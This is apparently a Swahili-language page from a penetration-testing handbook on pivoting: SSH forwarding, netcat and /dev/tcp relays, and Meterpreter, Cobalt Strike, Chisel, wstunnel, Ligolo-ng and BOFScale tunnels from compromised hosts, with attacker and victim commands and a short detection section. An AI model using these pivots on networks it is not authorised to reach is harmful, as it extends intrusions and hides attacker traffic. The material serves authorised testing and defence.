# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Uelekezaji wa Njia na Usambazaji wa Porti

{{#include ../banners/hacktricks-training.md}}

Ili kuchapisha huduma ya ndani ya HTTP au TCP kupitia relay ya umma, angalia [kufichua huduma za ndani kwenye intaneti](expose-local-to-the-internet.md). Sura hii inahusu usambazaji na kuhamia kati ya mashine.

## <span class="translation-source-anchor" id="nmap-tip"></span>Kidokezo cha Nmap

> [!WARNING]
> Usaidizi wa Nmap kwa seva mbadala una mipaka kwenye miunganisho ya TCP na hauathiri uchanganuzi wa ping, porti au ugunduzi wa mfumo wa uendeshaji. Wakati kichanganuzi kiko nyuma ya seva mbadala ya SOCKS, **zima ugunduzi wa seva pangishi** (`-Pn`) na utumie **uchanganuzi wa muunganisho wa TCP** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Mashine -> Mashine-rukia -> InternalA -> InternalB**

Amri ya mwisho hutumia chaguo za Evil-WinRM `-u` na `-i` kutambua akaunti na mashine pangishi ya WinRM; porti yake chaguomsingi ya WinRM ni 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH inaweza kusambaza miunganisho ya X11, porti za TCP za aina yoyote na soketi za kikoa cha Unix kupitia chaneli yake iliyosimbwa kwa njia fiche.<sup>[[6]](#references)</sup>

Muunganisho wa picha wa SSH (X)

`-Y` huwasha usambazaji wa X11 unaoaminika na `-C` huomba mbano wa data inayosambazwa.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Port2Port ya mbali

Fungua porti mpya kwenye seva ya SSH --> Porti nyingine

Usambazaji wa mbali (`-R`) husikiliza kwenye seva ya SSH na kuunganisha upande wa ndani; anwani mahususi ya kufungamanisha hudhibiti violesura vinavyoweza kufikia kisikilizaji hicho.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Porti ya ndani --> Mashine iliyodukuliwa (SSH) --> Third_box:Port

Usambazaji wa ndani (`-L`) husikiliza kwenye mteja na kuunganisha kwenye lengwa kutoka upande wa seva ya SSH.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Porti kwenda mtandao wa mashine pangishi (proxychains)

Porti ya ndani --> Mashine iliyodukuliwa (SSH) --> Popote

Usambazaji unaobadilika (`-D`) huunda kisikilizaji cha ndani cha SOCKS4/SOCKS5 ambacho miunganisho yake hufunguliwa kutoka upande wa mbali.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>Kuruka kati ya mashine nyingi kwa ProxyJump

`-J`/`ProxyJump` huunganisha kwenye lengwa kupitia mashine pangishi moja au zaidi za kurukia, zikitenganishwa kwa koma. Chaguo za usambazaji bado ni za muunganisho wa mwisho wa SSH, kwa hiyo kisikilizaji cha SOCKS hapa chini hufungua miunganisho kuelekea kwenye lengwa la ndani `internal-target`, si kutoka kwenye ngome ya kwanza. Hii inakuepusha kuingia kwenye mashine ya kurukia na kuwasha kiteja kingine cha SSH huko.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Chaguo mahususi kwa seva pangishi za kurukia yanapaswa kuwekwa kwenye `~/.ssh/config`; usanidi wa mstari wa amri uliokusudiwa kwa seva lengwa hautumiki moja kwa moja kwa seva pangishi za kati.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Uelekezaji Upya wa Mlango wa Mawasiliano

Hii ni muhimu kupata makombora ya nyuma kutoka kwa seva pangishi za ndani kupitia DMZ hadi kwenye seva pangishi yako:

Mipangilio ya seva ya `GatewayPorts` hudhibiti kama uelekezaji wa mbali unaweza kufungamanishwa zaidi ya kiolesura cha loopback; chaguo-msingi lake ni `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>Handaki la VPN

Mfano huu unaotegemea root huunda vifaa vya handaki kwenye seva pangishi zote mbili. Seva lazima iruhusu uelekezaji wa tun na akaunti iliyochaguliwa lazima iweze kufikia kifaa cha tun; `PermitRootLogin yes` ni njia mojawapo ya kutumia akaunti ya `root` hapa.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Washa uelekezaji kwenye upande wa Seva

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Weka njia mpya kwenye upande wa kiteja

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Usalama – Shambulio la Terrapin (CVE-2023-48795)**  
> OpenSSH 9.6 iliongeza kiendelezi cha strict-KEX ili kukabiliana na shambulio la Terrapin linalolenga uadilifu wa usafirishaji wa data katika hatua za mwanzo. Sasisha ncha zote mbili inapowezekana na ufuate mwongozo wa wauzaji kwa utekelezaji wa zamani badala ya kudhani kuwa chaneli iliyopitishwa inalindwa na toleo pekee.<sup>[[8]](#references)</sup>

## SSHUTTLE

Unaweza **kupitisha handaki** kupitia **ssh** kwa **trafiki** yote inayoelekea kwenye **mtandao mdogo** kupitia seva pangishi.\
Kwa mfano, kuelekeza trafiki yote inayoenda 10.10.10.0/24

`sshuttle` hutoa uwakala wa uwazi kupitia SSH na inasaidia kuchagua mitandao midogo na amri maalum ya SSH kama inavyoonyeshwa hapa chini.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Unganisha kwa kutumia ufunguo wa faragha

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

`portfwd` ya Metasploit inasaidia uelekezaji wa ndani na wa mbali, huku moduli yake ya seva mbadala ya SOCKS ikikusudiwa kufanya kazi pamoja na njia za kipindi au `autoroute`, na husikiliza kwenye mlango 1080 kwa chaguo-msingi katika mifano hii.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Mlango wa ndani --> Seva pangishi iliyoathiriwa (kipindi kinachotumika) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Njia nyingine:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Beacon ya Cobalt Strike inaweza kupitisha miunganisho ya SOCKS4a/SOCKS5 kupitia Beacon; `rportfwd` hufungamanisha kwenye seva pangishi iliyoathiriwa, huku `rportfwd_local` ikianzisha muunganisho wa lengwa kutoka kwa kiteja cha Cobalt Strike.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>Proksi ya SOCKS

Fungua mlango kwenye Seva ya Timu kwenye violesura vinavyopaswa kuelekeza trafiki kupitia Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> Katika hali hii, **mlango hufunguliwa kwenye seva pangishi ya Beacon**, si kwenye Seva ya Timu, na trafiki hutumwa kwa Seva ya Timu kisha kutoka hapo kwenda kwa seva pangishi:mlango uliobainishwa.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Mwongozo wa uelekezaji wa mlango wa kurudi nyuma unabainisha tabia ifuatayo:<sup>[[14]](#references)</sup>

- Uelekezaji wa mlango wa kurudi nyuma wa Beacon umeundwa **kupeleka trafiki kwa njia fiche hadi kwenye Seva ya Timu, si kuipitisha kati ya mashine mahususi**.
- Trafiki **hupitishwa kwa njia fiche ndani ya trafiki ya C2 ya Beacon**, ikijumuisha viungo vya P2P.
- Kwa kawaida, milango ya nambari kubwa huepuka vizuizi vya milango inayohitaji mapendeleo maalum, lakini sera za mfumo wa uendeshaji lengwa na huduma ambazo tayari zinasikiliza bado hutumika.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port ya ndani

> [!WARNING]
> Katika hali hii, **mlango hufunguliwa kwenye seva pangishi ya Beacon**, si kwenye Seva ya Timu, na **trafiki hutumwa kwa mteja wa Cobalt Strike** (si kwa Seva ya Timu), kisha kutoka hapo kwenda kwa seva pangishi:mlango uliobainishwa.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>Mchanganyiko wa mtandao wa juu wa Yggdrasil katika nafasi ya mtumiaji kwa kutumia yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) hujiunga na mtandao mseto wa IPv6 uliosimbwa kwa njia fiche wa Yggdrasil bila kiolesura cha TUN au mapendeleo ya msimamizi. Hutoa kisikilizaji cha ndani cha SOCKS5 kwa miunganisho inayoingia kwenye mtandao wa juu na uelekezaji wa TCP kwenda pande zote mbili.<sup>[[64]](#references)</sup> Njia ya upitishaji lazima iweze kufikia rika lililowekwa, na kifaa cha mwisho cha opereta lazima pia kiungane na mtandao mseto ili kufikia anwani yake ya mtandao wa juu.<sup>[[65]](#references)</sup>

Tengeneza usanidi na uongeze URI ya rika linaloweza kufikiwa kwenye sehemu yake ya `Peers`, kisha uchague kisikilizaji cha SOCKS au hali ya kufichua mlango wa mbali.<sup>[[64]](#references)[[65]](#references)</sup> Hali ya pili hufichua huduma iliyofungwa kwenye `127.0.0.1:8080` kupitia mlango `18080` wa anwani ya Yggdrasil ya nodi, si kwenye Intaneti ya kawaida. Kwenye mtandao mseto wa umma, nodi nyingine za mtandao wa juu zinaweza kufikia huduma iliyofichuliwa, kwa hiyo muunganisho wa rika si mpaka wa kudhibiti ufikiaji.<sup>[[64]](#references)[[66]](#references)</sup> Amri zilizo hapa chini ni utekelezaji mbadala wa nodi hiyo hiyo.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Wakala wa Go unaweza kupachika mfumo wa nafasi ya mtumiaji badala ya kuanzisha mchakato tofauti wa `yggstack`. ESET iliandika kuhusu utekelezaji uliotengeneza utambulisho mpya wa Ed25519 kila unapoanza, na hivyo kubadilisha anwani yake ya IPv6 ya mtandao wa juu, na kuweka `NodeInfo` tupu pamoja na `NodeInfoPrivacy` ili kupunguza metadata ya nodi inayofichuliwa. Iliwasiliana na kituo cha HTTPS ndani ya mtandao mseto na ingeweza kufichua kisikilizaji cha ndani cha TCP kupitia anwani yake ya mtandao wa juu.<sup>[[64]](#references)[[67]](#references)</sup>

Mtandao wa juu unaweza kuficha lengwa la mwisho lisitambulike katika mwonekano wa kawaida wa trafiki inayotoka, lakini hauwezi kuficha miunganisho ya rika au anwani ya IP ya chanzo inayoonekana kwa rika za moja kwa moja. Yggdrasil haitoi kutokujulikana.<sup>[[66]](#references)[[67]](#references)</sup> Tazama [faragha ya mtandao na muunganisho usiojulikana](../privacy/network-privacy-and-anonymous-connectivity.md) ili kuelewa tofauti kati ya usafirishaji uliosimbwa kwa njia fiche na kutokujulikana.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: uelekezaji wa TCP katika nafasi ya mtumiaji bila akaunti

Tailcat hutumia njia ya data ya WireGuard/uvukaji wa NAT/DERP ya Tailscale bila kutumia njia yake ya udhibiti. Haihitaji akaunti ya Tailscale wala ruhusa za msimamizi, na haisakinishi njia za mtandao za seva pangishi wala kubadilisha DNS. Tofauti na [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) au [tailnet ya BOFScale ndani ya mchakato](#bofscale---cdn-fronted-in-process-tailnet), seva hushiriki *anwani ya tailcat* kupitia njia tofauti. Mteja hutumia anwani hiyo kufikia mlango unaotolewa na nodi ya mbali.<sup>[[62]](#references)</sup>

Kwa huduma ya TCP ambayo tayari inasikiliza kwenye mlango `4444` kwenye nodi ya mbali, anzisha `serve` hapo na upitishe anwani iliyochapishwa kwa `forward` kwenye mteja. Amri ya pili hufunga `127.0.0.1:18080` kwa chaguomsingi, kwa hivyo mchakato wa ndani unaotumia soketi za kawaida za TCP pekee unaweza kuunganishwa kwenye mlango huo wa loopback huku Tailcat ikibeba trafiki yake hadi kwenye mlango wa mbali `4444`.<sup>[[62]](#references)</sup> Nambari za milango si maalum kwa Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Anwani hiyo ina ufunguo wa umma wa WireGuard wa seva na, kwa chaguomsingi katika matoleo ya sasa, ufunguo wa awali unaoshirikiwa. Ichukulie kama kitambulisho cha siri: seva isiyo na vizuizi humkubali rika anayejua anwani hiyo. Anwani ya muda huacha kufanya kazi seva inapotoka. Ufunguo `default` uliohifadhiwa hufanya `serve` ya kawaida itumie tena anwani thabiti katika uendeshaji unaofuata, kwa hiyo angalia ujumbe wa uanzishaji na uweke vizuizi kwa wateja kwa `serve --allow` iwapo anwani inaweza kufichuka.<sup>[[62]](#references)</sup>

Miunganisho inaweza kutumia njia ya moja kwa moja ya UDP au relay ya DERP. Hii huepusha hitaji la kikoa mahususi cha C2, lakini haifanyi shughuli za mtandao kutoweka.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - tailnet ya ndani ya mchakato inayotumia CDN mbele yake

[BOFScale](https://github.com/NetSPI/BOFscale) huendesha mtandao funiko wa Tailscale uliorekebishwa ndani ya implant ya Windows C2 bila kusakinisha kiendeshi au huduma ya TUN. Vipengele vyake vitatu ni BOF-PE ya `c-shared` ya CGo ya asinchroni `tailscaled`, BOF-PE ndogo ya C++ inayowasiliana na API ya ndani, na daraja la TCP-hadi-SOCKS5 la asinchroni `socksportfwd`.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>TS2021 na DERP zinazooana na CDN

Kwa kawaida Tailscale hutumia uboreshaji wa HTTP wa kipekee kwa ajili ya chaneli ya udhibiti ya TS2021 inayotumia Noise na relay ya DERP. BOFScale huhifadhi mitiririko hiyo ya baiti lakini huiwasilisha kupitia WebSocket za RFC 6455, kwa kutumia `Sec-WebSocket-Protocol: ts2021` au `derp`, ili chanzo cha Headscale/DERP kinachodhibitiwa na mwendeshaji kiweze kuwekwa nyuma ya CDN inayokubali tu uboreshaji wa kawaida wa WebSocket. Mteja uliorekebishwa hujaribu tena TS2021 kupitia WebSocket baada ya HTTP `500`, hujaribu tena DERP baada ya HTTP `426`, na hufanya kipiga simu cha WebSocket cha DERP kiheshimu usanidi wa proksi wa seva pangishi; BOF huweka `TS_DEBUG_DERP_WS_CLIENT=1` ili kuruka jaribio la kwanza linalojulikana kushindwa.<sup>[[53]](#references)[[54]](#references)</sup>

CDN na proksi ya chanzo lazima zihifadhi uboreshaji wa WebSocket kwa `/ts2021` na `/derp`, zisambaze `/key` kama HTTP ya kawaida, na zizime muda wa kuisha wa ndani wa kusoma/kuandika kwa sababu vipindi vya relay vinaweza kubaki wazi bila kikomo. Usanidi wa Headscale uliotolewa huwasha `verify_clients`, huchapisha ramani ya DERP iliyopachikwa ya mwendeshaji pekee, na huacha `derp.urls` tupu ili kuzuia kurudi kwenye relay zinazoendeshwa na Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Daemon ya ndani ya mchakato na udhibiti wa bomba lenye jina

Isipobatilishwa, sehemu ya kuingilia ya BOF huanzisha `tailscaled` kwa kutumia `-tun=userspace-networking`, `-state mem:`, na `-no-logs-no-support`, kisha huunda bomba lenye jina la UUID. Huelekeza stdout/stderr ya Go kupitia bomba la mfumo wa uendeshaji hadi API ya matokeo ya Beacon, kwa hiyo daemon kamili na mazingira ya Go hubaki yakiendeshwa, lakini hali na kumbukumbu hazihifadhiwi kwenye saraka ya Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

Mteja mwepesi huiga API ya ndani ya Tailscale ya HTTP/1.0 kupitia bomba hilo. Hufungua bomba kwa kutumia `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` kwa sababu safu ya `safesocket` ya daemon huiga mteja wa bomba, hutuma `Tailscale-Cap: 125`, na kuelekeza API ya ndani kwenye `up`, `down`, `status`, utangazaji wa njia, na shughuli za kuzima.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Usiondoe BOF-PE ya Go iliyopakiwa kwa mkono baada ya kuiomba daemon izime: goroutine za runtime na garbage collector zinaweza kuendelea kutekeleza msimbo kutoka kwenye kumbukumbu ambayo loader huondoa. Endesha `tailscaled` katika mchakato wa kutupwa, kisha usitishe mchakato huo kwa usafishaji wa mwisho.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Elekeza trafiki iliyoanzishwa na mwenyeji kupitia SOCKS5 ya userspace

Miunganisho inayoingia ya tailnet na njia za subnet zilizotangazwa hufanya kazi ndani ya stack ya mtandao ya userspace, lakini michakato ya kawaida kwenye mwenyeji aliyeathiriwa haina njia ya OS kuingia kwenye overlay. Kwa hiyo, `socksportfwd` husikiliza kwenye mlango wa TCP unaoelekea kwa mwathiriwa, hujadiliana kuhusu `NO AUTH` ya SOCKS5 na kisikilizaji cha daemon cha `0.0.0.0:1080`, hutuma `CONNECT` kwa lengwa la tailnet, na kupeleka data katika pande zote mbili bila kusubiri.< Lengwa likiwa jina la MagicDNS, hutumia `ATYP_DOMAIN`, na hivyo kufanya `tailscaled` itatue jina hilo bila kulifichua kwa kitatuzi cha Windows.<sup>[[53]](#references)[[54]](#references)</sup>

Mtiririko wa chini kabisa wa opereta umeonyeshwa hapa chini; nodi ya opereta na implant lazima zitumie jozi za binary zilizorekebishwa kwa sababu Tailscale ya kawaida haiwezi kupitisha muundo huu wa CDN.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Usambazaji wa ndani unaweza kutenganisha kisikilizaji kinachoonekana cha uthibitishaji na zana ya relay: shurutisha mashine ithibitishe utambulisho kwenye mlango uliofungwa wa mwenyeji aliyeathiriwa, kisha usambaze muunganisho huo kupitia tailnet hadi `ntlmrelayx`, na upeleke relay kuendelea hadi AD CS, LDAP, HTTP, SMB, au lengwa jingine linalooana. Angalia [Kulazimisha uthibitishaji wa WebDAV NTLM](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) na [Relay ya ESC8 hadi AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) kwa hatua mahususi za kila udhaifu; BOFScale ni njia ya usafirishaji pekee.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Ugunduzi

Tafuta mchanganyiko wa viashiria badala ya kiashiria kimoja dhaifu: runtime ya Go ndani ya mchakato ambao kwa kawaida hautumii Go, bomba la UUID lenye SDDL ruhusu `D:(A;;GA;;;WD)`, kisikilizaji cha SOCKS kisichotarajiwa kwenye `0.0.0.0:1080`, na WebSocket za TLS zinazodumu kwa muda mrefu kuelekea anwani za CDN. Ukaguzi wa TLS ukiwa umewashwa, tia alama kwa `Sec-WebSocket-Protocol: derp` au `ts2021` wakati mchakato unaomiliki si huduma ya `tailscaled` iliyoidhinishwa. Sheria za `bofscale.yar` za hifadhi hii ya msimbo hutoa saini za kumbukumbu kwa vipengele vyote vitatu vya BOF-PE.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Mradi huu hutoa vituo vya mwisho vya handaki za wavuti kama vile `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp`, na `tunnel.php`; pakia kituo kimoja cha mwisho kinachotumika kabla ya kuanzisha proksi ya ndani.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Unaweza kuipakua kutoka ukurasa wa matoleo wa [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel husafirisha trafiki ya TCP/UDP kupitia HTTP kwa kutumia muunganisho unaolindwa na SSH; tumia miundo ya mteja/seva inayoendana na uthibitishe sintaksia ya amri ya toleo lililochaguliwa.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>sokis

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Usambazaji wa mlango

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) husafirisha usambazaji tuli au wa nguvu kupitia WebSocket, HTTP/2, au WebTransport (HTTP/3 kupitia QUIC). Miundo ya sasa inasaidia TCP, UDP, soketi za Unix, stdio, SOCKS5, upitishaji kupitia proksi ya HTTP, na visikilizaji vya proksi-wazi vya Linux katika hali za kuelekeza na kurudi nyuma.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Uelekezaji wa SOCKS5 wa kurudi nyuma

Endesha seva kwenye mashine ya mshambuliaji na ufanye uelekezaji uanzishe muunganisho wa nje kwa kutumia `-R`. Katika mwelekeo huu, kisikilizaji cha SOCKS5 huundwa kwenye **seva** , huku miunganisho iliyoombwa ikitoka kwenye mtandao wa **mteja/uelekezaji** .<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Uelekezaji tuli wa kurudi nyuma hutumia mwelekeo huohuo. Kwa mfano, amri ifuatayo hufichua `10.10.10.20:445`, kama inavyofikiwa na uelekezaji, kwenye porti ya loopback ya mshambuliaji `8445`:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Maelezo ya trafiki ya kutoka na usafirishaji

- Ongeza `-p http://user:pass@proxy:8080` kwenye mteja ili kupitia proksi ya HTTP iliyoainishwa. Tumia `socks5h://127.0.0.1:1080` katika wateja kama vile `curl` (au washa DNS inayopitia proksi kwenye programu) ili majina ya ndani yatatuliwe upande wa pili wa handaki badala ya kuvuja kwa kitatuzi cha ndani.<sup>[[52]](#references)</sup>
- `wss://` huchagua WebSocket iliyolindwa kwa TLS. Mteja wa `https://` huchagua HTTP/2, lakini uwekaji akiba au ubadilishaji wa HTTP/1 unaofanywa na proksi za nyuma/CDN mara nyingi huvunja mtiririko wa njia mbili; wakati wa kujaribu hali hii, fanya seva ya wstunnel ipatikane moja kwa moja.<sup>[[52]](#references)</sup>
- `wts://` huchagua WebTransport kupitia QUIC. Anzisha seva kwa `--enable-webtransport` (au URL ya kusikiliza ya `wts://`) na uruhusu UDP kwenye porti ya kusikilizia. Hali hii haiwezi kupita kwenye proksi ya kawaida ya HTTP `CONNECT`, kwa sababu proksi hiyo husafirisha TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Mradi wa upstream unaonya dhidi ya kuchukulia cheti chake kilichopachikwa, kilichojisaini chenyewe, kama kinga ya faragha. Pendelea cheti maalum halali pamoja na `--tls-verify-certificate` (au mTLS), weka visikilizaji vya proksi kwenye loopback isipokuwa ufikiaji wa mbali unakusudiwe, na pitisha itifaki ambazo tayari ni salama kwenye handaki pale usiri unapohitajika.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Mwongozo wa kuanza haraka wa Ligolo-ng unaeleza kiolesura cha TUN kwenye proksi, uthibitishaji wa alama ya kidole ya cheti kwa wakala, na usanidi wa njia za mtandao unaopitishwa kwenye handaki.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Kuweka handaki

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Kuunganisha na kusikiliza kwa wakala

Ligolo-ng inaweza kuongeza visikilizaji kwenye wakala vinavyoelekeza kwenye anwani ya upande wa proksi, na masafa yake yaliyohifadhiwa ya `240.0.0.0/4` yanaweza kuelekezwa ili kufikia huduma za ndani za wakala.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Kufikia porti za ndani za wakala

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

